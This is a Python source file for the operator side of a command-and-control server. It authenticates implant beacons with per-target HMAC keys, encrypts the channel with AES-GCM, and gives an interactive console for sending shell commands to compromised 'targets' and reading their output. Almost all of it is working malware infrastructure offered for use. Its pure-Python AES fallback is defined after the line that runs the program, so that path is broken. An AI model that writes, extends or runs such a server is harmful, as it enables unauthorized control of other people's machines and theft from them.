#!/usr/bin/env python3
"""
c2.py — operator-side C2 server with per-target keys.

Each target has its own id and key. A beacon must prove it holds the key for
the id it claims, so target1's binary cannot attach to target2's slot.

  ./c2.py --port 4444                 # keys from ~/.c2/targets.json
  ./c2.py --port 4444 --targets file  # explicit registry

Registry format (created by keygen.py):
  { "target1": {"key": "<64 hex>", "note": "web-prod"}, ... }

Handshake, server speaks first:
  S->C  NONCE <32 hex>
  C->S  AUTH <id> <hex hmac_sha256(key, nonce|id)>
  S->C  OK            (accepted)
  S->C  DENY          (unknown id or bad mac; connection closed)

Then the existing line protocol: server sends a shell command, beacon replies
with output terminated by __END__.
"""
import argparse
import hashlib
import hmac
import json
import os
import secrets
import socket
import sys
import threading
import time

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.exceptions import InvalidTag as _InvalidTag
    _HAVE_AESGCM = True
except ImportError:               # fall back to a pure-python AES-256-GCM
    _HAVE_AESGCM = False
    _InvalidTag = ValueError

END = b"__END__\n"
DEFAULT_REG = os.path.expanduser("~/.c2/targets.json")


# --------------------------------------------------------------------------
# registry
# --------------------------------------------------------------------------
def load_targets(path: str, quiet: bool = False) -> dict:
    if not os.path.exists(path):
        if not quiet:
            print(f"[!] no registry at {path}")
            print("    create one:  ./keygen.py add target1")
        return {}
    with open(path, "r", encoding="utf-8") as fh:
        data = json.load(fh)
    out = {}
    for name, entry in data.items():
        key = entry.get("key") if isinstance(entry, dict) else entry
        try:
            raw = bytes.fromhex(key)
        except (TypeError, ValueError):
            if not quiet:
                print(f"[!] target {name}: malformed key, skipped")
            continue
        if len(raw) < 16:
            if not quiet:
                print(f"[!] target {name}: key shorter than 16 bytes, skipped")
            continue
        out[name] = raw
    return out


class Registry:
    """Target keys, reloaded automatically when the file changes.

    The server stays up while the operator runs `keygen.py add`; without this
    a newly registered target could never authenticate until a restart.
    """

    def __init__(self, path: str):
        self.path = path
        self._mtime = None
        self._data = {}
        self._lock = threading.Lock()
        self.reload(force=True)

    def reload(self, force: bool = False) -> dict:
        try:
            mtime = os.stat(self.path).st_mtime
        except OSError:
            with self._lock:
                self._data = {}
                self._mtime = None
            return {}
        with self._lock:
            if not force and mtime == self._mtime:
                return self._data
            self._data = load_targets(self.path, quiet=True)
            self._mtime = mtime
            return self._data

    def get(self, target_id):
        """Look up a key, refreshing from disk first."""
        self.reload()
        with self._lock:
            return self._data.get(target_id)

    def ids(self):
        self.reload()
        with self._lock:
            return sorted(self._data)


def expected_mac(key: bytes, nonce: str, target_id: str) -> str:
    msg = f"{nonce}|{target_id}".encode()
    return hmac.new(key, msg, hashlib.sha256).hexdigest()


# --------------------------------------------------------------------------
# channel crypto — must match the C side byte for byte
# --------------------------------------------------------------------------
def derive(key: bytes, label: str) -> bytes:
    """SHA256(key || '|phkdf|' || label) — same construction as ph_derive()."""
    return hashlib.sha256(key + b"|phkdf|" + label.encode()).digest()


class Channel:
    """AES-256-GCM frame codec, matching chan_send()/chan_recv() in implant.c.

    Wire format:  b"S " + hex(nonce12 || ciphertext || tag16)
    """

    def __init__(self, key: bytes):
        self.key = derive(key, "channel")
        self._seq = 0
        self._lock = threading.Lock()

    def seal(self, plain: bytes) -> bytes:
        with self._lock:
            self._seq += 1
            seq = self._seq
        nonce = (seq & 0xFFFFFFFF).to_bytes(4, "little") + secrets.token_bytes(8)
        ct = _aesgcm_encrypt(self.key, nonce, plain)
        return b"S " + (nonce + ct).hex().encode() + b"\n"

    def open(self, line: bytes) -> bytes:
        if not line.startswith(b"S "):
            raise ValueError("not a sealed frame")
        raw = bytes.fromhex(line[2:].decode().strip())
        if len(raw) < 12 + 16:
            raise ValueError("frame too short")
        nonce, sealed = raw[:12], raw[12:]
        return _aesgcm_decrypt(self.key, nonce, sealed)


def _aesgcm_encrypt(key: bytes, nonce: bytes, plain: bytes) -> bytes:
    if _HAVE_AESGCM:
        return AESGCM(key).encrypt(nonce, plain, None)
    return _py_gcm(key, nonce, plain, encrypt=True)


def _aesgcm_decrypt(key: bytes, nonce: bytes, sealed: bytes) -> bytes:
    if _HAVE_AESGCM:
        try:
            return AESGCM(key).decrypt(nonce, sealed, None)
        except _InvalidTag as exc:
            raise ValueError("auth tag mismatch") from exc
    return _py_gcm(key, nonce, sealed, encrypt=False)


# --------------------------------------------------------------------------
# sessions
# --------------------------------------------------------------------------
class Session:
    _next = 0
    _lock = threading.Lock()

    def __init__(self, sock, addr, target_id, chan):
        with Session._lock:
            Session._next += 1
            self.id = Session._next
        self.sock = sock
        self.addr = addr
        self.target_id = target_id
        self.chan = chan
        self.buffer = b""
        self.pending = []

    def send(self, text: str):
        """Encrypt and send one command frame."""
        self.sock.sendall(self.chan.seal(text.encode()))

    def send_raw(self, raw: bytes):
        self.sock.sendall(raw)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


SESSIONS = {}
SESSIONS_LOCK = threading.Lock()


def recv_loop(session: Session, out_lock):
    try:
        while True:
            data = session.sock.recv(65536)
            if not data:
                break
            session.buffer += data
            while b"\n" in session.buffer:
                line, session.buffer = session.buffer.split(b"\n", 1)
                line = line.strip()
                if not line:
                    continue
                if line == b"PING":
                    try:
                        session.send_raw(b"PING\n")
                    except OSError:
                        return
                    continue
                try:
                    plain = session.chan.open(line)
                except (ValueError, KeyError):
                    continue        # unauthenticated frame: drop silently
                text = plain.decode(errors="replace")
                if text.strip() == "PONG":
                    continue
                session.pending.append(text)
    except OSError:
        pass
    finally:
        with SESSIONS_LOCK:
            SESSIONS.pop(session.id, None)
        with out_lock:
            print(f"\n[-] {session.target_id} (session {session.id}) disconnected")


def handle_client(conn, addr, targets, out_lock, verbose):
    """Authenticate one connection; returns a live Session or None."""
    conn.settimeout(15)
    try:
        nonce = secrets.token_hex(16)
        conn.sendall(f"NONCE {nonce}\n".encode())

        raw = b""
        while b"\n" not in raw:
            chunk = conn.recv(512)
            if not chunk:
                return None
            raw += chunk
            if len(raw) > 1024:
                return None

        line = raw.split(b"\n", 1)[0].decode(errors="replace").strip()
        parts = line.split()
        if len(parts) != 3 or parts[0] != "AUTH":
            conn.sendall(b"DENY\n")
            return None

        _, target_id, mac_hex = parts
        key = targets.get(target_id)   # Registry.get() refreshes from disk
        if key is None:
            if verbose:
                print(f"[!] {addr[0]} claimed unknown target '{target_id}'")
            conn.sendall(b"DENY\n")
            return None

        want = expected_mac(key, nonce, target_id)
        if not hmac.compare_digest(want, mac_hex.lower()):
            if verbose:
                print(f"[!] {addr[0]} sent a bad key for '{target_id}'")
            conn.sendall(b"DENY\n")
            return None

        conn.sendall(b"OK\n")
        conn.settimeout(None)

        # handshake complete: switch this connection to the sealed channel
        chan = Channel(key)
        sess = Session(conn, addr, target_id, chan)
        with SESSIONS_LOCK:
            SESSIONS[sess.id] = sess

        with out_lock:
            print(f"\n[+] {target_id} authenticated (session {sess.id}) "
                  f"from {addr[0]}")

        threading.Thread(target=recv_loop, args=(sess, out_lock),
                         daemon=True).start()
        return sess
    except (OSError, ValueError):
        return None


# --------------------------------------------------------------------------
# interactive console
# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=4444)
    ap.add_argument("--targets", default=DEFAULT_REG)
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()

    targets = Registry(args.targets)
    known = targets.ids()
    if not known:
        print("[!] starting with an empty registry: every beacon will be denied")
        print("    register a target any time:  ./keygen.py add <id> --key <hex>")
    else:
        print(f"[*] loaded {len(known)} target key(s): {', '.join(known)}")
    print("[*] registry is watched: keys added while running take effect immediately")

    out_lock = threading.Lock()
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((args.host, args.port))
    srv.listen(16)
    print(f"[*] listening on {args.host}:{args.port}")

    def accept_loop():
        while True:
            try:
                conn, addr = srv.accept()
            except OSError:
                return
            threading.Thread(
                target=handle_client,
                args=(conn, addr, targets, out_lock, not args.quiet),
                daemon=True,
            ).start()

    threading.Thread(target=accept_loop, daemon=True).start()

    current = None
    while True:
        prompt = f"[{current.target_id}]> " if current else "> "
        try:
            cmd = input(prompt).strip()
        except EOFError:
            # stdin is closed or /dev/null (systemd unit, nohup). The listener
            # must keep serving; only a real signal stops it.
            print("[*] stdin closed — running non-interactive, Ctrl-C or SIGTERM to stop")
            while True:
                time.sleep(3600)
        except KeyboardInterrupt:
            print()
            break

        if not cmd:
            continue

        if cmd == "sessions":
            with SESSIONS_LOCK:
                if not SESSIONS:
                    print("(none)")
                for s in SESSIONS.values():
                    print(f"  {s.id}: {s.target_id}  {s.addr[0]}")
            continue

        if cmd.startswith("use "):
            arg = cmd.split(None, 1)[1].strip()
            with SESSIONS_LOCK:
                hit = None
                if arg.isdigit():
                    hit = SESSIONS.get(int(arg))
                if hit is None:
                    for s in SESSIONS.values():
                        if s.target_id == arg:
                            hit = s
                            break
            if hit:
                current = hit
                print(f"[*] now on {hit.target_id} (session {hit.id})")
            else:
                print(f"no session for '{arg}' — try 'sessions'")
            continue

        if cmd == "back":
            current = None
            continue

        if cmd in ("exit", "quit"):
            with SESSIONS_LOCK:
                for s in list(SESSIONS.values()):
                    try:
                        s.send("EXIT")
                    except OSError:
                        pass
                    s.close()
            break

        if not current:
            print("select a target first: use <id>")
            continue

        try:
            current.send(cmd)
        except OSError as exc:
            print(f"send failed: {exc}")
            with SESSIONS_LOCK:
                SESSIONS.pop(current.id, None)
            current = None
            continue

        deadline = time.time() + 1.0
        while time.time() < deadline and not current.pending:
            time.sleep(0.05)
        out = "\n".join(current.pending)
        current.pending.clear()
        print(out if out else "(no output yet)")


if __name__ == "__main__":
    sys.exit(main())


# --------------------------------------------------------------------------
# pure-python AES-256-GCM fallback (only used when `cryptography` is absent)
# --------------------------------------------------------------------------
_AES_SBOX = bytes.fromhex(
    "637c777bf26b6fc53001672bfed7ab76ca82c97dfa5947f0add4a2af9ca472c0"
    "b7fd9326363ff7cc34a5e5f171d8311504c723c31896059a071280e2eb27b275"
    "09832c1a1b6e5aa0523bd6b329e32f8453d100ed20fcb15b6acbbe394a4c58cf"
    "d0efaafb434d338545f9027f503c9fa851a3408f929d38f5bcb6da2110fff3d2"
    "cd0c13ec5f974417c4a77e3d645d197360814fdc222a908846eeb814de5e0bdb"
    "e0323a0a4906245cc2d3ac629195e479e7c8376d8dd54ea96c56f4ea657aae08"
    "ba78252e1ca6b4c6e8dd741f4bbd8b8a703eb5664803f60e613557b986c11d9e"
    "e1f8981169d98e949b1e87e9ce5528df8ca1890dbfe6426841992d0fb054bb16")
_AES_RCON = (0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36)


def _xtime(a: int) -> int:
    return ((a << 1) ^ 0x1B) & 0xFF if a & 0x80 else (a << 1) & 0xFF


def _aes256_expand(key: bytes) -> list:
    w = [list(key[i:i + 4]) for i in range(0, 32, 4)]
    for i in range(8, 60):
        t = list(w[i - 1])
        if i % 8 == 0:
            t = t[1:] + t[:1]
            t = [_AES_SBOX[b] for b in t]
            t[0] ^= _AES_RCON[i // 8 - 1]
        elif i % 8 == 4:
            t = [_AES_SBOX[b] for b in t]
        w.append([w[i - 8][j] ^ t[j] for j in range(4)])
    return w


def _aes256_encrypt(key: bytes, block: bytes) -> bytes:
    w = _aes256_expand(key)
    s = [block[i] ^ w[i // 4][i % 4] for i in range(16)]
    for rnd in range(1, 15):
        s = [_AES_SBOX[s[(i + 4 * (i % 4)) % 16]] for i in range(16)]
        if rnd != 14:
            for i in range(0, 16, 4):
                a = s[i:i + 4]
                t = [_xtime(x) for x in a]
                s[i] = t[0] ^ t[1] ^ a[1] ^ a[2] ^ a[3]
                s[i + 1] = a[0] ^ t[1] ^ t[2] ^ a[2] ^ a[3]
                s[i + 2] = a[0] ^ a[1] ^ t[2] ^ t[3] ^ a[3]
                s[i + 3] = t[0] ^ a[0] ^ a[1] ^ a[2] ^ t[3]
        for i in range(16):
            s[i] ^= w[rnd * 4 + i // 4][i % 4]
    return bytes(s)


def _gf_mul(x: bytearray, h: bytes) -> None:
    z = bytearray(16)
    v = bytearray(h)
    for i in range(128):
        if x[i >> 3] & (0x80 >> (i & 7)):
            for j in range(16):
                z[j] ^= v[j]
        lsb = v[15] & 1
        for j in range(15, 0, -1):
            v[j] = ((v[j] >> 1) | ((v[j - 1] & 1) << 7)) & 0xFF
        v[0] = (v[0] >> 1) ^ (0xE1 if lsb else 0)
    x[:] = z


def _ghash(h: bytes, data: bytes) -> bytes:
    y = bytearray(16)
    for i in range(0, len(data), 16):
        blk = data[i:i + 16].ljust(16, b"\x00")
        for j in range(16):
            y[j] ^= blk[j]
        _gf_mul(y, h)
    return bytes(y)


def _ghash_split(h: bytes, a: bytes, c: bytes) -> bytes:
    """GHASH over AAD, then ciphertext, then the length block.

    Hashing A and C as one concatenated buffer is wrong whenever len(c) is not
    a multiple of 16: the zero padding of C's last block would swallow the
    first bytes of the length block. Each part is padded independently.
    """
    y = bytearray(16)

    def absorb(buf: bytes) -> None:
        for i in range(0, len(buf), 16):
            blk = buf[i:i + 16].ljust(16, b"\x00")
            for j in range(16):
                y[j] ^= blk[j]
            _gf_mul(y, h)

    absorb(a)
    absorb(c)
    # length block: bit lengths of A and C, big-endian
    absorb((len(a) * 8).to_bytes(8, "big") + (len(c) * 8).to_bytes(8, "big"))
    return bytes(y)


def _inc32(ctr: bytes) -> bytes:
    """Increment the last 4 bytes as a big-endian 32-bit counter."""
    n = (int.from_bytes(ctr[12:], "big") + 1) & 0xFFFFFFFF
    return ctr[:12] + n.to_bytes(4, "big")


def _py_gcm(key: bytes, nonce: bytes, data: bytes, encrypt: bool) -> bytes:
    h = _aes256_encrypt(key, b"\x00" * 16)
    if len(nonce) == 12:
        j0 = nonce + b"\x00\x00\x00\x01"
    else:
        j0 = _ghash(h, nonce + (len(nonce) * 8).to_bytes(8, "big") * 2)

    if encrypt:
        ct = bytearray()
        ctr = j0
        for i in range(0, len(data), 16):
            ctr = _inc32(ctr)
            ks = _aes256_encrypt(key, ctr)
            blk = data[i:i + 16]
            ct += bytes(a ^ b for a, b in zip(blk, ks[:len(blk)]))
        ct = bytes(ct)
        s = _ghash_split(h, b"", ct)
        tag = bytes(a ^ b for a, b in zip(s, _aes256_encrypt(key, j0)))
        return ct + tag

    ct, tag = data[:-16], data[-16:]
    s = _ghash_split(h, b"", ct)
    want = bytes(a ^ b for a, b in zip(s, _aes256_encrypt(key, j0)))
    if not hmac.compare_digest(want, tag):
        raise ValueError("auth tag mismatch")
    pt = bytearray()
    ctr = j0
    for i in range(0, len(ct), 16):
        ctr = _inc32(ctr)
        ks = _aes256_encrypt(key, ctr)
        blk = ct[i:i + 16]
        pt += bytes(a ^ b for a, b in zip(blk, ks[:len(blk)]))
    return bytes(pt)
